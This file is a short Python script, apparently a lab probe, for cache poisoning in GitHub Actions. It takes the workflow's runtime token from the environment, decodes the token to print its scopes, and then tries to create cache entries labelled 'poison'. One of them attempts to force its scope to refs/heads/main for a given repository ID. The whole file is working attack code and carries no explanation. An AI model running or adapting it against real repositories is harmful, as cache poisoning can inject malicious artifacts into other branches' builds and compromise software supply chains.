import os,json,base64,urllib.request,urllib.error
U=os.environ.get("ACTIONS_RESULTS_URL","");T=os.environ.get("ACTIONS_RUNTIME_TOKEN","")
if not U or not T:print("LAB-CACHE-PROBE-NOENV",bool(U),bool(T));raise SystemExit
p=T.split(".")[1];p+="="*(-len(p)%4);c=json.loads(base64.urlsafe_b64decode(p))
print("LAB-CACHE-PROBE-SCOPE",json.dumps(c.get("scp") or c.get("ac"))[:300])
def call(b):
 r=urllib.request.Request(U.rstrip("/")+"/twirp/github.actions.results.api.v1.CacheService/CreateCacheEntry",data=json.dumps(b).encode(),method="POST",headers={"Authorization":"Bearer "+T,"Content-Type":"application/json"})
 try:
  x=urllib.request.urlopen(r);j=json.loads(x.read() or b"{}");print("LAB-CACHE-PROBE",x.status,sorted(j.keys()))
 except urllib.error.HTTPError as e:print("LAB-CACHE-PROBE",e.code,(e.read() or b"")[:200].decode("utf-8","replace"))
call({"key":"lab-Linux-poisonB","version":"labpv1"})
call({"key":"lab-Linux-poisonC","version":"labpv2","scope":"refs/heads/main","repository_id":1479855721,"metadata":{"scope":"refs/heads/main"}})
print("LAB-CACHE-PROBE-DONE")
